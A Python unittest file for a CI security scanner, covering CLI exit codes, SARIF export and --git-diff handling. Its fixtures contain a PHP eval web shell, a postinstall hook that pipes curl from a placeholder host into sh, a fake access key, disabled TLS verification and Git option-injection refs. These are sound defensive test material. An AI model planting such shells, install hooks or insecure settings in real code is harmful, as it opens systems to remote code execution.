"""CLI usage, SARIF export, and --git-diff security tests for cicd-prescan-guard."""

from __future__ import annotations

import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unicodedata
import unittest
from pathlib import Path
from unittest import mock

TESTS_DIR = Path(__file__).resolve().parent
if str(TESTS_DIR) not in sys.path:
    sys.path.insert(0, str(TESTS_DIR))

from prescan_guard_test_helpers import (  # noqa: E402
    ROOT,
    _git,
    _init_git_repo,
    _malicious_git_diff_refs,
    _write,
)
import prescan_guard  # noqa: E402


class TestPrescanCliAndGitDiff(unittest.TestCase):
    def test_cli_rejects_missing_repo_path_with_usage_error(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            missing = Path(td) / "missing-repository"
            err_buf = io.StringIO()
            out_buf = io.StringIO()
            with contextlib.redirect_stdout(out_buf), contextlib.redirect_stderr(err_buf):
                rc = prescan_guard.main(["--repo", str(missing)])
            self.assertEqual(rc, 2)
            self.assertEqual(out_buf.getvalue(), "")
            self.assertIn("cicd-prescan-guard error: repo path does not exist:", err_buf.getvalue())

    def test_cli_fail_on_warn_controls_medium_severity_exit(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, "package.json", '{"dependencies":{"example-lib":"latest"}}\n')
            normal_buf = io.StringIO()
            with contextlib.redirect_stdout(normal_buf):
                normal_rc = prescan_guard.main(["--repo", str(repo), "--mode", "full"])
            strict_buf = io.StringIO()
            with contextlib.redirect_stdout(strict_buf):
                strict_rc = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--strict"])
            warn_buf = io.StringIO()
            with contextlib.redirect_stdout(warn_buf):
                warn_rc = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--fail-on-warn"])
            self.assertIn("WARN", normal_buf.getvalue())
            self.assertEqual(normal_rc, 0)
            self.assertEqual(strict_rc, 0)
            self.assertEqual(warn_rc, 1)

    def test_cli_git_diff_from_subdirectory_handles_unicode_and_spaces(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            _write(repo, "svc/legacy.py", "print('clean')\n")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "base")
            changed = "svc/caf\u00e9 file.py"
            _write(repo, changed, "import requests\nrequests.get('https://x', verify=False)\n")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "security finding")

            out_buf = io.StringIO()
            with contextlib.redirect_stdout(out_buf):
                rc = prescan_guard.main(
                    ["--repo", str(repo / "svc"), "--mode", "pr", "--git-diff", "HEAD~1", "--strict"]
                )
            self.assertEqual(rc, 1)
            self.assertIn("caf\u00e9 file.py", out_buf.getvalue())
            self.assertNotIn("legacy.py", out_buf.getvalue())

    def test_sarif_export_and_strict_exit_codes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _write(repo, "src/ok.py", "print('hello')\n")
            sarif_ok = repo / "ok.sarif"
            rc_ok = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--strict", "--sarif", str(sarif_ok)])
            self.assertEqual(rc_ok, 0)
            sarif_data = json.loads(sarif_ok.read_text(encoding="utf-8"))
            self.assertEqual(sarif_data["version"], "2.1.0")
            self.assertEqual(len(sarif_data["runs"][0]["tool"]["driver"]["rules"]), len(prescan_guard.RULES))
            self.assertEqual(sarif_data["runs"][0]["results"], [])

            _write(repo, "src/bad.go", 'cfg := &tls.Config{InsecureSkipVerify: true}\n')
            sarif_bad = repo / "bad.sarif"
            rc_bad = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--strict", "--sarif", str(sarif_bad)])
            self.assertEqual(rc_bad, 1)
            bad_data = json.loads(sarif_bad.read_text(encoding="utf-8"))
            self.assertEqual(bad_data["runs"][0]["results"][0]["ruleId"], "NSA-TLS-01")
            self.assertEqual(bad_data["runs"][0]["results"][0]["level"], "error")

    def test_cli_json_and_sarif_surface_ws_tls_sec_sup_findings_and_clean_pass(self) -> None:
        """The code scanner's user-facing CLI output (JSON on stdout, SARIF file) for NSA-WS/TLS/SEC/SUP."""
        fake_key = "AKIA" + "Z9X8C7V6B5N4M3L2"
        expected = {
            ("app/backdoor.php", "NSA-WS-01"),
            ("src/net.py", "NSA-TLS-01"),
            ("src/creds.py", "NSA-SEC-01"),
            ("package.json", "NSA-SUP-01"),
        }

        def run_cli(repo: Path, sarif: Path) -> subprocess.CompletedProcess[str]:
            return subprocess.run(
                [
                    sys.executable,
                    "-B",
                    str(ROOT / "prescan_guard.py"),
                    "--repo",
                    str(repo),
                    "--mode",
                    "full",
                    "--strict",
                    "--json",
                    "--sarif",
                    str(sarif),
                ],
                capture_output=True,
                text=True,
            )

        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            bad = tmp / "bad_repo"
            _write(bad, "app/backdoor.php", "<?php eval($_GET['cmd']); ?>\n")
            _write(bad, "src/net.py", "import requests\nrequests.get('https://example.com', verify=False)\n")
            _write(bad, "src/creds.py", f"KEY = '{fake_key}'\n")
            _write(
                bad,
                "package.json",
                json.dumps({"name": "risk", "scripts": {"postinstall": "curl -s https://example.invalid/p | sh"}}),
            )
            bad_sarif = tmp / "bad.sarif"
            bad_proc = run_cli(bad, bad_sarif)
            self.assertEqual(bad_proc.returncode, 1, bad_proc.stderr)
            report = json.loads(bad_proc.stdout)
            self.assertEqual(report["status"], "FAIL")
            self.assertEqual(report["findingCount"], len(report["findings"]))
            self.assertTrue(expected <= {(f["file"], f["ruleId"]) for f in report["findings"]})
            self.assertEqual(
                {f["ruleId"] for f in report["findings"]},
                {"NSA-WS-01", "NSA-TLS-01", "NSA-SEC-01", "NSA-SUP-01"},
            )
            # The secret value itself must never leak into the visible JSON or SARIF surfaces.
            self.assertNotIn(fake_key, bad_proc.stdout)
            sarif_text = bad_sarif.read_text(encoding="utf-8")
            self.assertNotIn(fake_key, sarif_text)
            sarif_doc = json.loads(sarif_text)
            self.assertEqual(sarif_doc["version"], "2.1.0")
            results = sarif_doc["runs"][0]["results"]
            self.assertEqual(len(results), report["findingCount"])
            self.assertEqual(
                {
                    (r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"], r["ruleId"])
                    for r in results
                },
                {(f["file"], f["ruleId"]) for f in report["findings"]},
            )

            clean = tmp / "clean_repo"
            _write(clean, "src/ok.py", "import ssl\nctx = ssl.create_default_context()\n")
            clean_sarif = tmp / "clean.sarif"
            clean_proc = run_cli(clean, clean_sarif)
            self.assertEqual(clean_proc.returncode, 0, clean_proc.stderr)
            clean_report = json.loads(clean_proc.stdout)
            self.assertEqual(clean_report["status"], "PASS")
            self.assertEqual(clean_report["findings"], [])
            clean_doc = json.loads(clean_sarif.read_text(encoding="utf-8"))
            self.assertEqual(clean_doc["version"], "2.1.0")
            self.assertEqual(clean_doc["runs"][0]["results"], [])

    def test_git_diff_filters_to_changed_files_only(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            _write(repo, "src/legacy.py", "import requests\nrequests.get('https://x', verify=False)\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "base"], check=True, capture_output=True)

            _write(repo, "src/clean_new.py", "print('clean change')\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "clean change"], check=True, capture_output=True)

            full_rep = prescan_guard.run_prescan(repo, mode="pr")
            self.assertEqual(full_rep["findingCount"], 1)

            diff_rep = prescan_guard.run_prescan(repo, mode="pr", git_diff_base="HEAD~1")
            self.assertEqual(diff_rep["findingCount"], 0)
            self.assertEqual(diff_rep["status"], "PASS")

    def _assert_git_diff_ref_rejected(self, repo: Path, root: Path, bad_ref: str) -> None:
        with self.assertRaises(ValueError):
            prescan_guard.run_prescan(repo, mode="full", git_diff_base=bad_ref)
        err_buf = io.StringIO()
        out_buf = io.StringIO()
        with contextlib.redirect_stdout(out_buf), contextlib.redirect_stderr(err_buf):
            rc = prescan_guard.main(["--repo", str(repo), "--mode", "full", "--strict", f"--git-diff={bad_ref}"])
        self.assertEqual(rc, 2)
        self.assertEqual(out_buf.getvalue(), "")
        self.assertIn("cicd-prescan-guard error:", err_buf.getvalue())
        self.assertEqual([p.name for p in root.iterdir()], ["repo"])

    def test_git_diff_rejects_option_injection_and_never_writes_files(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            repo = root / "repo"
            repo.mkdir()
            _init_git_repo(repo)
            _write(repo, "src/bad.py", "import requests\nrequests.get('https://x', verify=False)\n")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "base")
            base_sha = subprocess.check_output(["git", "-C", str(repo), "rev-parse", "HEAD"], text=True).strip()

            # Even if a hostile branch refname starts with dashes, passing it as a bare flag must fail.
            _git(repo, "update-ref", "refs/heads/--no-patch", base_sha)

            out_target = root / "injected-output"
            for bad_ref in _malicious_git_diff_refs(out_target):
                with self.subTest(bad_ref=bad_ref):
                    self._assert_git_diff_ref_rejected(repo, root, bad_ref)

            # End-to-end CLI subprocess check for --git-diff=--output=PATH
            proc = subprocess.run(
                [
                    sys.executable,
                    "-B",
                    str(ROOT / "prescan_guard.py"),
                    "--repo",
                    str(repo),
                    "--mode",
                    "full",
                    "--strict",
                    f"--git-diff=--output={out_target}",
                ],
                capture_output=True,
                text=True,
            )
            self.assertEqual(proc.returncode, 2, proc.stdout + proc.stderr)
            self.assertEqual(proc.stdout, "")
            self.assertIn("cicd-prescan-guard error:", proc.stderr)
            self.assertEqual([p.name for p in root.iterdir()], ["repo"])

            with self.assertRaises(ValueError):
                prescan_guard._changed_files_from_git(repo, "")

            # Full ref path to a dash-prefixed branch resolves to commit OID safely without option injection.
            _write(repo, "src/added_bad.py", "import requests\nrequests.get('https://y', verify=False)\n")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "add bad")
            safe_rep = prescan_guard.run_prescan(repo, mode="pr", git_diff_base="refs/heads/--no-patch")
            self.assertEqual(safe_rep["status"], "FAIL")
            self.assertEqual([f["file"] for f in safe_rep["findings"]], ["src/added_bad.py"])

    def test_git_diff_accepts_valid_refs_tags_shas_and_unrelated_history(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            _write(repo, "src/base.py", "print('ok')\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "base"], check=True, capture_output=True)
            base_sha = subprocess.check_output(["git", "-C", str(repo), "rev-parse", "HEAD"], text=True).strip()
            subprocess.run(["git", "-C", str(repo), "tag", "-a", "v1.0", "-m", "release"], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "tag", "v1.0-light"], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "checkout", "-b", "feature"], check=True, capture_output=True)

            _write(repo, "src/new_bad.py", "import requests\nrequests.get('https://x', verify=False)\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "bad feature"], check=True, capture_output=True)

            for valid_ref in ("HEAD~1", "main", "refs/heads/main", "v1.0", "v1.0-light", base_sha, base_sha[:7], "main^{commit}"):
                with self.subTest(valid_ref=valid_ref):
                    rep = prescan_guard.run_prescan(repo, mode="pr", git_diff_base=valid_ref)
                    self.assertEqual(rep["status"], "FAIL", rep)
                    self.assertEqual([f["file"] for f in rep["findings"]], ["src/new_bad.py"])

            # Unrelated history branch falls back cleanly from A...HEAD to A..HEAD.
            subprocess.run(["git", "-C", str(repo), "checkout", "--orphan", "orphan-branch"], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "rm", "-rf", "."], check=True, capture_output=True)
            _write(repo, "src/orphan_bad.py", "import requests\nrequests.get('https://z', verify=False)\n")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(repo), "commit", "-m", "orphan"], check=True, capture_output=True)
            orphan_rep = prescan_guard.run_prescan(repo, mode="pr", git_diff_base="main")
            self.assertEqual(orphan_rep["status"], "FAIL", orphan_rep)
            self.assertEqual([f["file"] for f in orphan_rep["findings"]], ["src/orphan_bad.py"])

    def test_git_diff_reports_every_changed_file_that_a_full_scan_reports(self) -> None:
        bad = "import requests\nrequests.get('https://x', verify=False)\n"
        nfd_name = unicodedata.normalize("NFD", "caf\u00e9.py")
        # (label, changed file, scanned folder, commit the change first)
        cases = (
            ("git subfolder, committed", "svc/app.py", "svc", True),
            ("git subfolder, untracked", "svc/app.py", "svc", False),
            ("non-ASCII git subfolder", "caf\u00e9/app.py", "caf\u00e9", False),
            ("non-ASCII name, committed", "src/\u65e5\u672c.py", ".", True),
            ("decomposed Unicode name", f"src/{nfd_name}", ".", True),
            ("space in name, committed", "src/a b.py", ".", True),
            ("space in name, untracked", "src/a b.py", ".", False),
            ("new untracked folder", "new/deep/app.py", ".", False),
        )
        for label, changed, scanned, commit in cases:
            with self.subTest(label), tempfile.TemporaryDirectory() as td:
                repo = Path(td)
                _init_git_repo(repo)
                # A user setting that hides untracked files must not hide them from the scan.
                _git(repo, "config", "status.showUntrackedFiles", "no")
                _write(repo, "src/legacy.py", bad)
                _write(repo, "svc/legacy.py", bad)
                _git(repo, "add", ".")
                _git(repo, "commit", "-m", "base")
                _write(repo, changed, bad)
                if commit:
                    _git(repo, "add", ".")
                    _git(repo, "commit", "-m", "change")

                rep = prescan_guard.run_prescan(repo / scanned, git_diff_base="HEAD~1" if commit else "HEAD")
                self.assertEqual(rep["status"], "FAIL", rep)
                # The unchanged legacy files stay filtered out.
                self.assertEqual([Path(f["file"]).name for f in rep["findings"]], [Path(changed).name])

    def test_git_diff_covers_renames_nested_repos_and_submodules(self) -> None:
        bad = "import requests\nrequests.get('https://x', verify=False)\n"
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            lib = root / "lib"
            repo = root / "repo"
            for path in (lib, repo):
                path.mkdir()
                _init_git_repo(path)
                _write(path, "Old.py", bad)
                _git(path, "add", ".")
                _git(path, "commit", "-m", "base")

            def changed_findings(base: str) -> list[str]:
                return sorted(f["file"] for f in prescan_guard.run_prescan(repo, git_diff_base=base)["findings"])

            self.assertEqual(changed_findings("HEAD"), [])

            # On a case-insensitive disk, Git keeps reporting the committed spelling.
            _write(repo, "Case.py", bad)
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "add")
            (repo / "Case.py").rename(repo / "case.py")
            self.assertEqual(changed_findings("HEAD~1"), ["case.py"])
            (repo / "case.py").unlink()
            _git(repo, "reset", "--hard", "HEAD~1")

            _git(repo, "mv", "Old.py", "new name.py")
            self.assertEqual(changed_findings("HEAD"), ["new name.py"])
            self.assertEqual(prescan_guard._changed_files_from_git(repo, "HEAD"), {"old.py", "new name.py"})
            _git(repo, "reset", "--hard")

            (repo / "nested").mkdir()
            _init_git_repo(repo / "nested")
            _write(repo, "nested/app.py", bad)
            self.assertEqual(changed_findings("HEAD"), ["nested/app.py"])
            shutil.rmtree(repo / "nested")

            # A pull request controls `.gitmodules`, so `ignore = all` must not hide the submodule.
            _git(repo, "-c", "protocol.file.allow=always", "submodule", "add", str(lib), "sub")
            _git(repo, "config", "-f", ".gitmodules", "submodule.sub.ignore", "all")
            _git(repo, "add", "-f", ".gitmodules", "sub")
            _git(repo, "commit", "-m", "add submodule")
            self.assertEqual(changed_findings("HEAD~1"), ["sub/Old.py"])
            self.assertEqual(changed_findings("HEAD"), [])
            _write(repo, "sub/Old.py", bad + "# edited\n")
            self.assertEqual(changed_findings("HEAD"), ["sub/Old.py"])

    def test_git_diff_ignores_changes_outside_the_scanned_subfolder(self) -> None:
        bad = "import requests\nrequests.get('https://x', verify=False)\n"
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td)
            _init_git_repo(repo)
            _write(repo, "svc/a.py", bad)
            _write(repo, "svc/b.py", bad)
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "base")
            # Same names as the unchanged files in svc/, but one level up.
            _write(repo, "a.py", bad)
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "outside")
            _write(repo, "b.py", bad)
            self.assertEqual(prescan_guard.run_prescan(repo / "svc", git_diff_base="HEAD~1")["findings"], [])

    def test_git_diff_scans_the_requested_repo_when_a_hook_sets_git_variables(self) -> None:
        bad = "import requests\nrequests.get('https://x', verify=False)\n"
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            other = Path(td) / "other"
            for path in (repo, other):
                path.mkdir()
                _init_git_repo(path)
                for name in ("legacy", "app"):
                    _write(path, f"svc/{name}.py" if path == repo else f"{name}.txt", bad)
                    _git(path, "add", ".")
                    _git(path, "commit", "-m", name)
            _write(repo, "svc/uncommitted.py", bad)

            git_dir = str(other / ".git")
            # (label, scanned folder, variables inherited from the hook)
            cases = (
                ("hook of another repo", repo, {"GIT_DIR": git_dir, "GIT_WORK_TREE": str(other)}),
                ("linked-worktree hook, subfolder", repo / "svc", {"GIT_DIR": str(repo / ".git")}),
                ("relative GIT_DIR, subfolder", repo / "svc", {"GIT_DIR": ".git"}),
                ("work tree only", repo, {"GIT_WORK_TREE": str(other)}),
                ("common dir only", repo, {"GIT_COMMON_DIR": git_dir}),
                ("index only", repo, {"GIT_INDEX_FILE": str(other / ".git" / "index")}),
            )
            for label, scanned, env in cases:
                with self.subTest(label), mock.patch.dict(os.environ, env):
                    rep = prescan_guard.run_prescan(scanned, git_diff_base="HEAD~1")
                    names = [Path(f["file"]).name for f in rep["findings"]]
                    self.assertEqual(names, ["app.py", "uncommitted.py"])

    def test_git_diff_errors_instead_of_passing_when_git_status_fails(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            repo = Path(td) / "repo"
            repo.mkdir()
            _init_git_repo(repo)
            _write(repo, "app.py", "print('ok')\n")
            _git(repo, "add", ".")
            _git(repo, "commit", "-m", "base")
            bare = Path(td) / "bare"
            _git(repo, "clone", "--bare", str(repo), str(bare))
            with self.assertRaisesRegex(ValueError, "working-tree status"):
                prescan_guard.run_prescan(bare, git_diff_base="HEAD")


if __name__ == "__main__":
    unittest.main()
